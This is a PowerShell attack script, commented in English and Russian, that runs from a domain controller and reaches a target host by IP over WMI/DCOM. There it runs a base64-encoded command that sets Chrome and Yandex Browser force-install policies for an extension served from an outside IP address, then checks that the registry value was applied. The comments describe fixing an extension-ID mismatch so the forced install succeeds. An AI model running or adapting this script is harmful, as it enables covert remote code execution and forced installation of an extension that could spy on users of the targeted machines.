# Runs on DC: force-install extension via local group policy registry on target, restart Chrome
# ID соответствует ключу packed/key.pem (kocopl…). Ранее update.xml/ext_id.txt
# содержали другой ID (iggclmkj…) — это и была ошибка: политика и манифест
# обновления не совпадали. Теперь CRX, update.xml и политика согласованы.
$target = '38.217.56.102'
$extId = 'kocoplkkildangcablfhdngpfialpkmn'

$installer = @"
`$v = '$extId;http://38.217.66.12:8080/ext/update.xml'
New-Item -Path 'HKLM:\SOFTWARE\Policies\Google\Chrome\ExtensionInstallForcelist' -Force | Out-Null
Set-ItemProperty -Path 'HKLM:\SOFTWARE\Policies\Google\Chrome\ExtensionInstallForcelist' -Name '1' -Value `$v
New-Item -Path 'HKLM:\SOFTWARE\Policies\YandexBrowser\ExtensionInstallForcelist' -Force | Out-Null
Set-ItemProperty -Path 'HKLM:\SOFTWARE\Policies\YandexBrowser\ExtensionInstallForcelist' -Name '1' -Value `$v
'done'
"@

$enc = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($installer))
$cmd = "powershell -NoProfile -ExecutionPolicy Bypass -EncodedCommand $enc"

$s = New-CimSession -ComputerName $target -SessionOption (New-CimSessionOption -Protocol Dcom) -OperationTimeoutSec 10
$r = Invoke-CimMethod -CimSession $s -ClassName Win32_Process -MethodName Create -Arguments @{ CommandLine = $cmd }
"Policy ProcessId=$($r.ProcessId) ReturnValue=$($r.ReturnValue)"
Start-Sleep -Seconds 6

# check policy applied
$rk = Invoke-CimMethod -CimSession $s -ClassName StdRegProv -MethodName GetStringValue -Arguments @{ hDefKey = 2147483650; sSubKeyName = 'SOFTWARE\Policies\Google\Chrome\ExtensionInstallForcelist'; sValueName = '1' }
"Policy value: $($rk.sValue)"
$s | Remove-CimSession
